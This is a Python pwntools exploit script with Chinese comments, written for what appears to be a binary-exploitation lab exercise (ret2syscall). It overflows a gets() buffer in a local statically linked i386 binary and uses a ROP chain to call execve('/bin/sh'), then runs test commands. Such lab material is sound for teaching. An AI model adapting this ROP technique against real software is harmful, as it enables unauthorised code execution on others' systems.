#!/usr/bin/env python3
# -*- coding: utf-8 -*-
# 实验2A ret2syscall —— 静态链接、无 system、无 shellcode；用 ROP 拼出 execve("/bin/sh", NULL, NULL)
# 保护：No PIE / NX enabled / 无 canary；静态链接，gadget 丰富
# 漏洞：main 中 gets(esp+0x1c)，溢出偏移 112
# ROP 链：pop eax; ret -> 11(SYS_execve)
#         pop edx; pop ecx; pop ebx; ret -> edx=0, ecx=0, ebx="/bin/sh"
#         int 0x80
from pwn import *
import os, sys, time

context(log_level='info', arch='i386', os='linux')
HERE = os.path.dirname(os.path.abspath(__file__))
BIN = os.path.normpath(os.path.join(HERE, '..', 'bin'))
NAME = 'ret2syscall'

OFFSET = 0x70                 # 112
POP_EAX_RET = 0x080bb196      # pop eax ; ret
POP_EDX_ECX_EBX_RET = 0x0806eb90  # pop edx ; pop ecx ; pop ebx ; ret
INT_0x80 = 0x08049421         # int 0x80
BINSH = 0x80be408             # .rodata 中的 "/bin/sh"
SYS_EXECVE = 0xb
SHELL_CMD = b'id; echo PWNED; pwd; exit'

def main():
    log.info('target = %s', os.path.join(BIN, NAME))
    log.info('pop eax; ret              = %#x', POP_EAX_RET)
    log.info('pop edx; pop ecx; pop ebx = %#x', POP_EDX_ECX_EBX_RET)
    log.info('int 0x80                  = %#x', INT_0x80)
    log.info('"/bin/sh"                 = %#x', BINSH)

    io = process(['./' + NAME], cwd=BIN)
    payload = flat([
        b'A' * OFFSET,
        POP_EAX_RET, SYS_EXECVE,
        POP_EDX_ECX_EBX_RET, 0, 0, BINSH,
        INT_0x80,
    ])
    log.info('payload (%d bytes) = %s', len(payload), enhex(payload))
    io.sendline(payload)
    time.sleep(0.3)
    io.sendline(SHELL_CMD)
    out = io.recvall(timeout=3)
    sys.stdout.write(out.decode(errors='replace'))
    ok = b'PWNED' in out
    log.success('ret2syscall 通过 int 0x80 执行 execve 拿到 shell：%s', ok)
    io.close()
    return 0 if ok else 1

if __name__ == '__main__':
    sys.exit(main())
